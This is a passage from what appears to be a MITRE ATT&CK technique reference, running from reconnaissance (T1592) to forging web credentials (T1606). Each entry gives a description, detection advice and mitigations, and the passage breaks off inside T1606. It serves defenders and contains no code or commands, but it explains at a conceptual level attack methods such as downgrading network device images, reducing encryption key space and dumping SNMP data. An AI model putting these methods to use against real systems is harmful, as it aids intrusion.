Adversaries may gather information about the victim's hosts that can be used during targeting. Information about hosts may include a variety of details, including administrative data (ex: name, assigned IP, functionality, etc.) as well as specifics regarding its configuration (ex: operating system, language, etc.).
Detect: Internet scanners may be used to look for patterns associated with malicious content designed to collect host information from visitors.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1592

## T1592.001: Gather Victim Host Information: Hardware
names: t1592.001
Tactic: reconnaissance
Adversaries may gather information about the victim's host hardware that can be used during targeting. Information about hardware infrastructure may include a variety of details such as types and versions on specific hosts, as well as the presence of additional components that might be indicative of added defensive protections (ex: card/biometric readers, dedicated encryption hardware, etc.).
Detect: Internet scanners may be used to look for patterns associated with malicious content designed to collect host hardware information from visitors.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1592/001

## T1592.002: Gather Victim Host Information: Software
names: t1592.002
Tactic: reconnaissance
Adversaries may gather information about the victim's host software that can be used during targeting. Information about installed software may include a variety of details such as types and versions on specific hosts, as well as the presence of additional components that might be indicative of added defensive protections (ex: antivirus, SIEMs, etc.).
Detect: Internet scanners may be used to look for patterns associated with malicious content designed to collect host software information from visitors.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1592/002

## T1592.003: Gather Victim Host Information: Firmware
names: t1592.003
Tactic: reconnaissance
Adversaries may gather information about the victim's host firmware that can be used during targeting. Information about host firmware may include a variety of details such as type and versions on specific hosts, which may be used to infer more information about hosts in the environment (ex: configuration, purpose, age/patch level, etc.).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1592/003

## T1592.004: Gather Victim Host Information: Client Configurations
names: t1592.004
Tactic: reconnaissance
Adversaries may gather information about the victim's client configurations that can be used during targeting. Information about client configurations may include a variety of details and settings, including operating system/version, virtualization, architecture (ex: 32 or 64 bit), language, and/or time zone.
Detect: Internet scanners may be used to look for patterns associated with malicious content designed to collect client configuration information from visitors.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1592/004

## T1593: Search Open Websites/Domains
names: t1593
Tactic: reconnaissance
Adversaries may search freely available websites and/or domains for information about victims that can be used during targeting. Information about victims may be available in various online sites, such as social media, news sites, or those hosting information about business operations such as hiring or requested/rewarded contracts.
Adversaries may search in different online sites depending on what information they seek to gather. Information from these sources may reveal opportunities for other forms of reconnaissance (ex: Phishing for Information or Search Open Technical Databases), establishing operational resources (ex: Establish Accounts or Compromise Accounts), and/or initial access (ex: External Remote Services or Phishing).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Audit: Scan public code repositories for exposed credentials or other sensitive information before making commits.
- Application Developer Guidance: Application developers uploading to public code repositories should be careful to avoid publishing sensitive information such as credentials and API keys.
Read more: https://attack.mitre.org/techniques/T1593

## T1593.001: Search Open Websites/Domains: Social Media
names: t1593.001
Tactic: reconnaissance
Adversaries may search social media for information about victims that can be used during targeting. Social media sites may contain various information about a victim organization, such as business announcements as well as information about the roles, locations, and interests of staff.
Adversaries may search in different social media sites depending on what information they seek to gather. Threat actors may passively harvest data from these sites, as well as use information gathered to create fake profiles/groups to entice victims into revealing specific information (i.e. Spearphishing Service). Information from these sources may reveal opportunities for other forms of reconnaissance (ex: Phishing for Information or Search Open Technical Databases), establishing operational resources (ex: Establish Accounts or Compromise Accounts), and/or initial access (ex: Spearphishing via Service).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1593/001

## T1593.002: Search Open Websites/Domains: Search Engines
names: t1593.002
Tactic: reconnaissance
Adversaries may use search engines to collect information about victims that can be used during targeting. Search engine services typically crawl online sites to index content and may provide users with specialized syntax to search for specific keywords or specific types of content (i.e. filetypes).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1593/002

## T1593.003: Search Open Websites/Domains: Code Repositories
names: t1593.003
Tactic: reconnaissance
Adversaries may search public code repositories for information about victims that can be used during targeting. Victims may store code in repositories on various third-party websites such as GitHub, GitLab, SourceForge, and BitBucket. Users typically interact with code repositories through a web application or command-line utilities such as git.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Application Developer Guidance: Application developers uploading to public code repositories should be careful to avoid publishing sensitive information such as credentials and API keys.
- Audit: Scan public code repositories for exposed credentials or other sensitive information before making commits.
Read more: https://attack.mitre.org/techniques/T1593/003

## T1594: Search Victim-Owned Websites
names: t1594
Tactic: reconnaissance
Adversaries may search websites owned by the victim for information that can be used during targeting. Victim-owned websites may contain a variety of details, including names of departments/divisions, physical locations, and data about key employees such as names, roles, and contact info (ex: Email Addresses). These sites may also have details highlighting business operations and relationships.
Adversaries may search victim-owned websites to gather actionable information. Information from these sources may reveal opportunities for other forms of reconnaissance (ex: Phishing for Information or Search Open Technical Databases), establishing operational resources (ex: Establish Accounts or Compromise Accounts), and/or initial access (ex: Trusted Relationship or Phishing).
Detect: Monitor for suspicious network traffic that could be indicative of adversary reconnaissance, such as rapid successions of requests indicative of web crawling and/or large quantities of requests originating from a single source (especially if the source is known to be associated with an adversary).
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1594

## T1595: Active Scanning
names: t1595
Tactic: reconnaissance
Adversaries may execute active reconnaissance scans to gather information that can be used during targeting. Active scans are those where the adversary probes victim infrastructure via network traffic, as opposed to other forms of reconnaissance that do not involve direct interaction.
Adversaries may perform different forms of active scanning depending on what information they seek to gather. These scans can also be performed in various ways, including using native features of network protocols such as ICMP. Information from these scans may reveal opportunities for other forms of reconnaissance (ex: Search Open Websites/Domains or Search Open Technical Databases), establishing operational resources (ex: Develop Capabilities or Obtain Capabilities), and/or initial access (ex: External Remote Services or Exploit Public-Facing Application).
Detect: Monitor network data for uncommon data flows.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1595

## T1595.001: Active Scanning: Scanning IP Blocks
names: t1595.001
Tactic: reconnaissance
Adversaries may scan victim IP blocks to gather information that can be used during targeting. Public IP addresses may be allocated to organizations by block, or a range of sequential addresses.
Adversaries may scan IP blocks in order to Gather Victim Network Information, such as which IP addresses are actively in use as well as more detailed information about hosts assigned these addresses. Scans may range from simple pings (ICMP requests and responses) to more nuanced scans that may reveal host software/versions via server banners or other network artifacts. Information from these scans may reveal opportunities for other forms of reconnaissance (ex: Search Open Websites/Domains or Search Open Technical Databases), establishing operational resources (ex: Develop Capabilities or Obtain Capabilities), and/or initial access (ex: External Remote Services).
Detect: Monitoring the content of network traffic can help detect patterns associated with active scanning activities.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1595/001

## T1595.002: Active Scanning: Vulnerability Scanning
names: t1595.002
Tactic: reconnaissance
Adversaries may scan victims for vulnerabilities that can be used during targeting. Vulnerability scans typically check if the configuration of a target host/application (ex: software and version) potentially aligns with the target of a specific exploit the adversary may seek to use.
These scans may also include more broad attempts to Gather Victim Host Information that can be used to identify more commonly known, exploitable vulnerabilities. Vulnerability scans typically harvest running software and version numbers via server banners, listening ports, or other network artifacts. Information from these scans may reveal opportunities for other forms of reconnaissance (ex: Search Open Websites/Domains or Search Open Technical Databases), establishing operational resources (ex: Develop Capabilities or Obtain Capabilities), and/or initial access (ex: Exploit Public-Facing Application).
Detect: Monitor and analyze traffic patterns and packet inspection associated to protocol(s) that do not follow the expected protocol standards and traffic flows (e.g extraneous packets that do not belong to established flows, gratuitous or anomalous traffic patterns, anomalous syntax, or structure).
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1595/002

## T1595.003: Active Scanning: Wordlist Scanning
names: t1595.003
Tactic: reconnaissance
Adversaries may iteratively probe infrastructure using brute-forcing and crawling techniques. While this technique employs similar methods to Brute Force, its goal is the identification of content and infrastructure rather than the discovery of valid credentials. Wordlists used in these scans may contain generic, commonly used names and file extensions or terms specific to a particular software. Adversaries may also create custom, target-specific wordlists using data gathered from other Reconnaissance techniques (ex: Gather Victim Org Information, or Search Victim-Owned Websites).
Detect: Monitor for suspicious network traffic that could be indicative of scanning, such as large quantities originating from a single source (especially if the source is known to be associated with an adversary/botnet).
Prevent:
- Disable or Remove Feature or Program: Remove or disable access to any systems, resources, and infrastructure that are not explicitly required to be available externally.
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1595/003

## T1596: Search Open Technical Databases
names: t1596
Tactic: reconnaissance
Adversaries may search freely available technical databases for information about victims that can be used during targeting. Information about victims may be available in online databases and repositories, such as registrations of domains/certificates as well as public collections of network data/artifacts gathered from traffic and/or scans.
Adversaries may search in different open databases depending on what information they seek to gather. Information from these sources may reveal opportunities for other forms of reconnaissance (ex: Phishing for Information or Search Open Websites/Domains), establishing operational resources (ex: Acquire Infrastructure or Compromise Infrastructure), and/or initial access (ex: External Remote Services or Trusted Relationship).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596

## T1596.001: Search Open Technical Databases: DNS/Passive DNS
names: t1596.001
Tactic: reconnaissance
Adversaries may search DNS data for information about victims that can be used during targeting. DNS information may include a variety of details, including registered name servers as well as records that outline addressing for a target’s subdomains, mail servers, and other hosts.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596/001

## T1596.002: Search Open Technical Databases: WHOIS
names: t1596.002
Tactic: reconnaissance
Adversaries may search public WHOIS data for information about victims that can be used during targeting. WHOIS data is stored by regional Internet registries (RIR) responsible for allocating and assigning Internet resources such as domain names. Anyone can query WHOIS servers for information about a registered domain, such as assigned IP blocks, contact information, and DNS nameservers.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596/002

## T1596.003: Search Open Technical Databases: Digital Certificates
names: t1596.003
Tactic: reconnaissance
Adversaries may search public digital certificate data for information about victims that can be used during targeting. Digital certificates are issued by a certificate authority (CA) in order to cryptographically verify the origin of signed content. These certificates, such as those used for encrypted web traffic (HTTPS SSL/TLS communications), contain information about the registered organization such as name and location.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596/003

## T1596.004: Search Open Technical Databases: CDNs
names: t1596.004
Tactic: reconnaissance
Adversaries may search content delivery network (CDN) data about victims that can be used during targeting. CDNs allow an organization to host content from a distributed, load balanced array of servers. CDNs may also allow organizations to customize content delivery based on the requestor’s geographical region.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596/004

## T1596.005: Search Open Technical Databases: Scan Databases
names: t1596.005
Tactic: reconnaissance
Adversaries may search within public scan databases for information about victims that can be used during targeting. Various online services continuously publish the results of Internet scans/surveys, often harvesting information such as active IP addresses, hostnames, open ports, certificates, and even server banners.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1596/005

## T1597: Search Closed Sources
names: t1597
Tactic: reconnaissance
Adversaries may search and gather information about victims from closed (e.g., paid, private, or otherwise not freely available) sources that can be used during targeting. Information about victims may be available for purchase from reputable private sources and databases, such as paid subscriptions to feeds of technical/threat intelligence data. Adversaries may also purchase information from less-reputable sources such as dark web or cybercrime blackmarkets.
Adversaries may search in different closed databases depending on what information they seek to gather. Information from these sources may reveal opportunities for other forms of reconnaissance (ex: Phishing for Information or Search Open Websites/Domains), establishing operational resources (ex: Develop Capabilities or Obtain Capabilities), and/or initial access (ex: External Remote Services or Valid Accounts).
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1597

## T1597.001: Search Closed Sources: Threat Intel Vendors
names: t1597.001
Tactic: reconnaissance
Adversaries may search private data from threat intelligence vendors for information that can be used during targeting. Threat intelligence vendors may offer paid feeds or portals that offer more data than what is publicly reported. Although sensitive details (such as customer names and other identifiers) may be redacted, this information may contain trends regarding breaches such as target industries, attribution claims, and successful TTPs/countermeasures.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1597/001

## T1597.002: Search Closed Sources: Purchase Technical Data
names: t1597.002
Tactic: reconnaissance
Adversaries may purchase technical information about victims that can be used during targeting. Information about victims may be available for purchase within reputable private sources and databases, such as paid subscriptions to feeds of scan databases or other data aggregation services. Adversaries may also purchase information from less-reputable sources such as dark web or cybercrime blackmarkets.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1597/002

## T1598: Phishing for Information
names: t1598
Tactic: reconnaissance
Adversaries may send phishing messages to elicit sensitive information that can be used during targeting. Phishing for information is an attempt to trick targets into divulging information, frequently credentials or other actionable information. Phishing for information is different from Phishing in that the objective is gathering data from the victim rather than executing malicious code.
All forms of phishing are electronically delivered social engineering. Phishing can be targeted, known as spearphishing. In spearphishing, a specific individual, company, or industry will be targeted by the adversary. More generally, adversaries can conduct non-targeted phishing, such as in mass credential harvesting campaigns.
Detect: Monitor and analyze traffic patterns and packet inspection associated to protocol(s) that do not follow the expected protocol standards and traffic flows (e.g extraneous packets that do not belong to established flows, gratuitous or anomalous traffic patterns, anomalous syntax, or structure).
Prevent:
- User Training: Users can be trained to identify social engineering techniques and spearphishing attempts.
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
Read more: https://attack.mitre.org/techniques/T1598

## T1598.001: Phishing for Information: Spearphishing Service
names: t1598.001
Tactic: reconnaissance
Adversaries may send spearphishing messages via third-party services to elicit sensitive information that can be used during targeting. Spearphishing for information is an attempt to trick targets into divulging information, frequently credentials or other actionable information. Spearphishing for information frequently involves social engineering techniques, such as posing as a source with a reason to collect information (ex: Establish Accounts or Compromise Accounts) and/or sending multiple, seemingly urgent messages.
Detect: Monitor social media traffic for suspicious activity, including messages requesting information as well as abnormal file or data transfers (especially those involving unknown, or otherwise suspicious accounts).
Prevent:
- User Training: Users can be trained to identify social engineering techniques and spearphishing attempts.
Read more: https://attack.mitre.org/techniques/T1598/001

## T1598.002: Phishing for Information: Spearphishing Attachment
names: t1598.002
Tactic: reconnaissance
Adversaries may send spearphishing messages with a malicious attachment to elicit sensitive information that can be used during targeting. Spearphishing for information is an attempt to trick targets into divulging information, frequently credentials or other actionable information. Spearphishing for information frequently involves social engineering techniques, such as posing as a source with a reason to collect information (ex: Establish Accounts or Compromise Accounts) and/or sending multiple, seemingly urgent messages.
Detect: Monitor network data for uncommon data flows.
Prevent:
- User Training: Users can be trained to identify social engineering techniques and spearphishing attempts.
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
Read more: https://attack.mitre.org/techniques/T1598/002

## T1598.003: Phishing for Information: Spearphishing Link
names: t1598.003
Tactic: reconnaissance
Adversaries may send spearphishing messages with a malicious link to elicit sensitive information that can be used during targeting. Spearphishing for information is an attempt to trick targets into divulging information, frequently credentials or other actionable information. Spearphishing for information frequently involves social engineering techniques, such as posing as a source with a reason to collect information (ex: Establish Accounts or Compromise Accounts) and/or sending multiple, seemingly urgent messages.
Detect: Monitor for suspicious email activity, such as numerous accounts receiving messages from a single unusual/unknown sender.
Prevent:
- User Training: Users can be trained to identify social engineering techniques and spearphishing attempts.
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
Read more: https://attack.mitre.org/techniques/T1598/003

## T1598.004: Phishing for Information: Spearphishing Voice
names: t1598.004
Tactic: reconnaissance
Adversaries may use voice communications to elicit sensitive information that can be used during targeting. Spearphishing for information is an attempt to trick targets into divulging information, frequently credentials or other actionable information. Spearphishing for information frequently involves social engineering techniques, such as posing as a source with a reason to collect information (ex: Impersonation) and/or creating a sense of urgency or alarm for the recipient.
Detect: Monitor call logs from corporate devices to identify patterns of potential voice phishing, such as calls to/from known malicious phone numbers.
Prevent:
- User Training: Users can be trained to identify and report social engineering techniques and spearphishing attempts, while also being suspicious of and verifying the identify of callers.
Read more: https://attack.mitre.org/techniques/T1598/004

## T1599: Network Boundary Bridging
names: t1599; network boundary bridging
Tactic: defense impairment
Adversaries may bridge network boundaries by compromising perimeter network devices or internal devices responsible for network segmentation. Breaching these devices may enable an adversary to bypass restrictions on traffic routing that otherwise separate trusted and untrusted networks.
Devices such as routers and firewalls can be used to create boundaries between trusted and untrusted networks. They achieve this by restricting traffic types to enforce organizational policy in an attempt to reduce the risk inherent in such connections. Restriction of traffic can be achieved by prohibiting IP addresses, layer 4 protocol ports, or through deep packet inspection to identify applications. To participate with the rest of the network, these devices can be directly addressable or transparent, but their mode of operation has no bearing on how the adversary can bypass them when compromised.
Detect: From a defender’s perspective, suspicious bridging is observed when network devices begin allowing traffic that contradicts existing segmentation or access policies.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Password Policies: Refer to NIST guidelines when creating password policies.
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles.
- Filter Network Traffic: Upon identifying a compromised network device being used to bridge a network boundary, block the malicious packets using an unaffected network device in path, such as a firewall or a router that has not been compromised.
Read more: https://attack.mitre.org/techniques/T1599

## T1599.001: Network Boundary Bridging: Network Address Translation Traversal
names: t1599.001; network address translation traversal
Tactic: defense impairment
Adversaries may bridge network boundaries by modifying a network device’s Network Address Translation (NAT) configuration. Malicious modifications to NAT may enable an adversary to bypass restrictions on traffic routing that otherwise separate trusted and untrusted networks.
Network devices such as routers and firewalls that connect multiple networks together may implement NAT during the process of passing packets between networks. When performing NAT, the network device will rewrite the source and/or destination addresses of the IP address header. Some network designs require NAT for the packets to cross the border device. A typical example of this is environments where internal networks make use of non-Internet routable addresses.
Detect: Defenders may observe unauthorized or anomalous changes to NAT configurations, including the addition of new translation rules or modifications to existing ones.
Prevent:
- Password Policies: Refer to NIST guidelines when creating password policies.
- Credential Access Protection: Some embedded network devices are capable of storing passwords for local accounts in either plain-text or encrypted formats.
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles.
Read more: https://attack.mitre.org/techniques/T1599/001

## T1600: Weaken Encryption
names: t1600; weaken encryption
Tactic: defense impairment
Adversaries may compromise a network device’s encryption capability in order to bypass encryption that would otherwise protect data communications.
Encryption can be used to protect transmitted network traffic to maintain its confidentiality (protect against unauthorized disclosure) and integrity (protect against unauthorized changes). Encryption ciphers are used to convert a plaintext message to ciphertext and can be computationally intensive to decipher without the associated decryption key. Typically, longer keys increase the cost of cryptanalysis, or decryption without the key.
Detect: Defenders may observe unauthorized modifications to encryption-related configuration files, firmware, or crypto modules on network devices.
Read more: https://attack.mitre.org/techniques/T1600

## T1600.001: Weaken Encryption: Reduce Key Space
names: t1600.001; reduce key space
Tactic: defense impairment
Adversaries may reduce the level of effort required to decrypt data transmitted over the network by reducing the cipher strength of encrypted communications.
Adversaries can weaken the encryption software on a compromised network device by reducing the key size used by the software to convert plaintext to ciphertext (e.g., from hundreds or thousands of bytes to just a couple of bytes). As a result, adversaries dramatically reduce the amount of effort needed to decrypt the protected information without the key.
Adversaries may modify the key size used and other encryption parameters using specialized commands in a Network Device CLI introduced to the system through Modify System Image to change the configuration of the device.
Detect: Defenders may observe attempts to alter cryptographic settings on network devices that reduce key strength or allowable cipher suites.
Read more: https://attack.mitre.org/techniques/T1600/001

## T1600.002: Weaken Encryption: Disable Crypto Hardware
names: t1600.002; disable crypto hardware
Tactic: defense impairment
Adversaries disable a network device’s dedicated hardware encryption, which may enable them to leverage weaknesses in software encryption in order to reduce the effort involved in collecting, manipulating, and exfiltrating transmitted data.
Many network devices such as routers, switches, and firewalls, perform encryption on network traffic to secure transmission across networks. Often, these devices are equipped with special, dedicated encryption hardware to greatly increase the speed of the encryption process as well as to prevent malicious tampering. When an adversary takes control of such a device, they may disable the dedicated hardware, for example, through use of Modify System Image, forcing the use of software to perform encryption on general processors. This is typically used in conjunction with attacks to weaken the strength of the cipher in software (e.g., Reduce Key Space).
Detect: Defenders may observe attempts to disable dedicated crypto hardware on network devices, often visible through anomalous CLI commands, unexpected firmware or configuration updates, and degraded encryption performance.
Read more: https://attack.mitre.org/techniques/T1600/002

## T1601: Modify System Image
names: t1601; modify system image
Tactic: defense impairment
Adversaries may make changes to the operating system of embedded network devices to weaken defenses and provide new capabilities for themselves. On such devices, the operating systems are typically monolithic and most of the device functionality and capabilities are contained within a single file.
To change the operating system, the adversary typically only needs to affect this one file, replacing or modifying it. This can either be done live in memory during system runtime for immediate effect, or in storage to implement the change on the next boot of the network device.
Detect: Defenders may observe adversary attempts to alter or replace a network device’s operating system image through anomalous CLI commands, unexpected firmware updates, integrity check failures, or mismatches in version and checksum validation.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Password Policies: Refer to NIST guidelines when creating password policies.
- Credential Access Protection: Some embedded network devices are capable of storing passwords for local accounts in either plain-text or encrypted formats.
- Code Signing: Many vendors provide digitally signed operating system images to validate the integrity of the software used on their platform.
Read more: https://attack.mitre.org/techniques/T1601

## T1601.001: Modify System Image: Patch System Image
names: t1601.001; patch system image
Tactic: defense impairment
Adversaries may modify the operating system of a network device to introduce new capabilities or weaken existing defenses. Some network devices are built with a monolithic architecture, where the entire operating system and most of the functionality of the device is contained within a single file. Adversaries may change this file in storage, to be loaded in a future boot, or in memory during runtime.
To change the operating system in storage, the adversary will typically use the standard procedures available to device operators. This may involve downloading a new file via typical protocols used on network devices, such as TFTP, FTP, SCP, or a console connection. The original file may be overwritten, or a new file may be written alongside of it and the device reconfigured to boot to the compromised image.
Detect: Defenders may observe adversary attempts to patch system images by monitoring for anomalous file transfers (TFTP, SCP, FTP) of image files, unauthorized CLI commands altering boot system variables, integrity check mismatches between running and baseline OS images, and runtime memory manipulation attempts.
Prevent:
- Boot Integrity: Some vendors of embedded network devices provide cryptographic signing to ensure the integrity of operating system images at boot time.
- Code Signing: Many vendors provide digitally signed operating system images to validate the integrity of the software used on their platform.
- Credential Access Protection: Some embedded network devices are capable of storing passwords for local accounts in either plain-text or encrypted formats.
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles.
Read more: https://attack.mitre.org/techniques/T1601/001

## T1601.002: Modify System Image: Downgrade System Image
names: t1601.002; downgrade system image
Tactic: defense impairment
Adversaries may install an older version of the operating system of a network device to weaken security. Older operating system versions on network devices often have weaker encryption ciphers and, in general, fewer/less updated defensive features.
On embedded devices, downgrading the version typically only requires replacing the operating system file in storage. With most embedded devices, this can be achieved by downloading a copy of the desired version of the operating system file and reconfiguring the device to boot from that file on next system restart. The adversary could then restart the device to implement the change immediately or they could wait until the next time the system restarts.
Detect: Defenders may observe adversary attempts to downgrade system images by monitoring for anomalous file transfers of OS image files (via TFTP, FTP, SCP), configuration changes pointing boot system variables to older image files, unexpected OS version strings after reboot, and checksum mismatches against approved baseline images.
Prevent:
- Multi-factor Authentication: Use multi-factor authentication for user and privileged accounts.
- Code Signing: Many vendors provide digitally signed operating system images to validate the integrity of the software used on their platform.
- Credential Access Protection: Some embedded network devices are capable of storing passwords for local accounts in either plain-text or encrypted formats.
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles.
Read more: https://attack.mitre.org/techniques/T1601/002

## T1602: Data from Configuration Repository
names: t1602; data from configuration repository
Tactic: collection
Adversaries may collect data related to managed devices from configuration repositories. Configuration repositories are used by management systems in order to configure, manage, and control data on remote systems. Configuration repositories may also facilitate remote access and administration of devices.
Adversaries may target these repositories in order to collect large quantities of sensitive system administration data. Data from configuration repositories may be exposed by various protocols and software and can store a wide variety of data, much of which may align with adversary Discovery objectives.
Detect: Defenders may observe adversary attempts to extract configuration data from management repositories by monitoring for anomalous SNMP queries, API calls, or protocol requests (e.g., NETCONF, RESTCONF) that enumerate system configuration.
Prevent:
- Update Software: Keep system images and software updated and migrate to SNMPv3.
- Software Configuration: Allowlist MIB objects and implement SNMP views.
- Network Segmentation: Segregate SNMP traffic on a separate management network.
- Filter Network Traffic: Apply extended ACLs to block unauthorized protocols outside the trusted network.
Read more: https://attack.mitre.org/techniques/T1602

## T1602.001: Data from Configuration Repository: SNMP (MIB Dump)
names: t1602.001; snmp (mib dump)
Tactic: collection
Adversaries may target the Management Information Base (MIB) to collect and/or mine valuable information in a network managed using Simple Network Management Protocol (SNMP).
The MIB is a configuration repository that stores variable information accessible via SNMP in the form of object identifiers (OID). Each OID identifies a variable that can be read or set and permits active management tasks, such as configuration changes, through remote modification of these variables. SNMP can give administrators great insight in their systems, such as, system information, description of hardware, physical location, and software packages. The MIB may also contain device operational information, including running configuration, routing table, and interface details.
Detect: Defenders may observe suspicious SNMP MIB enumeration through abnormal queries for large sets of OIDs, repeated SNMP GETBULK/GETNEXT requests, or queries originating from non-administrative IP addresses.
Prevent:
- Software Configuration: Allowlist MIB objects and implement SNMP views.
- Update Software: Keep system images and software updated and migrate to SNMPv3.
- Encrypt Sensitive Information: Configure SNMPv3 to use the highest level of security (authPriv) available.
- Network Intrusion Prevention: Configure intrusion prevention devices to detect SNMP queries and commands from unauthorized sources.
Read more: https://attack.mitre.org/techniques/T1602/001

## T1602.002: Data from Configuration Repository: Network Device Configuration Dump
names: t1602.002; network device configuration dump
Tactic: collection
Adversaries may access network configuration files to collect sensitive data about the device and the network. The network configuration is a file containing parameters that determine the operation of the device. The device typically stores an in-memory copy of the configuration while operating, and a separate configuration on non-volatile storage to load after device reset. Adversaries can inspect the configuration files to reveal information about the target network and its layout, the network device and its software, or identifying legitimate accounts and credentials for later use.
Detect: Defenders may observe adversary attempts to collect or export full device configurations by detecting unusual SNMP queries, Smart Install (SMI) activity, or CLI/API commands that request running or startup configuration dumps.
Prevent:
- Encrypt Sensitive Information: Configure SNMPv3 to use the highest level of security (authPriv) available.
- Network Segmentation: Segregate SNMP traffic on a separate management network.
- Network Intrusion Prevention: Configure intrusion prevention devices to detect SNMP queries and commands from unauthorized sources.
- Software Configuration: Allowlist MIB objects and implement SNMP views.
Read more: https://attack.mitre.org/techniques/T1602/002

## T1606: Forge Web Credentials
names: t1606; forge web credentials
Tactic: credential access
Adversaries may forge credential materials that can be used to gain access to web applications or Internet services. Web applications and services (hosted in cloud SaaS environments or on-premise servers) often use session cookies, tokens, or other materials to authenticate and authorize user access.
Adversaries may generate these credential materials in order to gain access to web resources. This differs from Steal Web Session Cookie, Steal Application Access Token, and other similar behaviors in that the credentials are new and forged by the adversary, rather than stolen or intercepted from legitimate users.
